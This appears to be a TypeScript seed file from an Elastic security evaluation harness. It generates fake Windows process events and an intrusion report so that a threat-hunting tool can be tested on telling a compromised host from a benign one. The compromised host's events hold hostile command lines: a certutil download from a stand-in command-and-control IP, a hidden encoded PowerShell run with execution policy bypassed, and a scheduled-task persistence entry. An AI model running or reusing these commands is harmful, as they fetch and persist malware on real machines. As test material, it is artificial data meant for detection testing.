/*
 * Copyright Elasticsearch B.V. and/or licensed to Elasticsearch B.V. under one
 * or more contributor license agreements. Licensed under the Elastic License
 * 2.0; you may not use this file except in compliance with the Elastic License
 * 2.0.
 */

import { HUNT_IOC_IP, HUNT_REPORTS_INDEX } from '@kbn/alertzero-journey-harness';
import type { SeedDocument } from './j2b_seed';

const BENIGN_IP = '198.51.100.20';

const POWERSHELL = 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe';
const CERTUTIL = 'C:\\Windows\\System32\\certutil.exe';
const SCHTASKS = 'C:\\Windows\\System32\\schtasks.exe';
const PAYLOAD = 'C:\\Users\\Public\\winupdchk.exe';

const DOWNLOAD_COMMAND = `certutil.exe -urlcache -split -f http://${HUNT_IOC_IP}/upd.bin ${PAYLOAD}`;
const POWERSHELL_COMMAND =
  'powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand SQBFAFgAIAAoAGcAYwAgAGMAOgBcAHAAKQA=';
const TASK_COMMAND = `schtasks.exe /create /tn WinUpdCheck /tr ${PAYLOAD} /sc onlogon /f`;

interface ProcessEvent {
  executable: string;
  commandLine: string;
  pid: number;
  destinationIp?: string;
}

/** One report and the process telemetry of two hosts: one that did what it says, one that did not. */
export const j3Seed = ({
  suffix = String(Date.now()),
  now = new Date(),
}: { suffix?: string; now?: Date } = {}) => {
  const id = suffix.replace(/\W/g, '');
  const reportId = `eval-j3-${id}`;
  const dataStream = `logs-endpoint.events.process-evalj3${id}`;
  const seededHost = `fin-ws-${id}`;
  const benignHost = `hr-ws-${id}`;

  const event = (
    host: string,
    n: number,
    { executable, commandLine, pid, destinationIp }: ProcessEvent
  ): SeedDocument => ({
    index: dataStream,
    id: `${host}-${n}`,
    document: {
      '@timestamp': new Date(now.getTime() - (10 - n) * 60_000).toISOString(),
      message: `process started: ${commandLine}`,
      event: { category: ['process'], type: ['start'], action: 'start' },
      host: { name: host, os: { type: 'windows' } },
      user: { name: 'j.doe' },
      process: {
        name: executable.slice(executable.lastIndexOf('\\') + 1),
        executable,
        command_line: commandLine,
        pid,
        entity_id: `${host}-${pid}`,
        parent: { name: 'cmd.exe', pid: 812 },
      },
      source: { ip: '10.0.0.5' },
      ...(destinationIp ? { destination: { ip: destinationIp, port: 80 } } : {}),
    },
  });

  const events: SeedDocument[] = [
    event(seededHost, 1, {
      executable: CERTUTIL,
      commandLine: DOWNLOAD_COMMAND,
      pid: 4101,
      destinationIp: HUNT_IOC_IP,
    }),
    event(seededHost, 2, { executable: POWERSHELL, commandLine: POWERSHELL_COMMAND, pid: 4102 }),
    event(seededHost, 3, { executable: SCHTASKS, commandLine: TASK_COMMAND, pid: 4103 }),
    event(benignHost, 4, {
      executable: CERTUTIL,
      commandLine: 'certutil.exe -verify C:\\certs\\intranet.cer',
      pid: 5101,
      destinationIp: BENIGN_IP,
    }),
    event(benignHost, 5, {
      executable: POWERSHELL,
      commandLine: 'powershell.exe -Command Get-Service -Name Spooler',
      pid: 5102,
    }),
    event(benignHost, 6, {
      executable: SCHTASKS,
      commandLine: 'schtasks.exe /query /fo LIST',
      pid: 5103,
    }),
  ];

  const body = [
    `Incident responders observed the following on the Windows host ${seededHost}.`,
    `The intruder used certutil.exe to download a payload from the command and control server ${HUNT_IOC_IP}, running: ${DOWNLOAD_COMMAND}`,
    `It then ran a hidden, base64 encoded PowerShell command: ${POWERSHELL_COMMAND}`,
    `For persistence it registered a scheduled task that starts the payload at logon: ${TASK_COMMAND}`,
  ].join('\n\n');

  const report = (spaceId: string): SeedDocument => ({
    index: HUNT_REPORTS_INDEX,
    id: reportId,
    document: {
      '@timestamp': now.toISOString(),
      space_id: spaceId,
      source: { name: reportId },
      content: {
        title: `Intrusion using certutil, encoded PowerShell and a scheduled task (${reportId})`,
        body_text: body,
        published_at: now.toISOString(),
      },
      severity: { level: 'high' },
      lineage: { extraction_method: 'eval_seed' },
      extracted: { relevance: 0.9, iocs: [{ type: 'ip', value: HUNT_IOC_IP }] },
    },
  });

  return { reportId, dataStream, seededHost, benignHost, events, body, report };
};
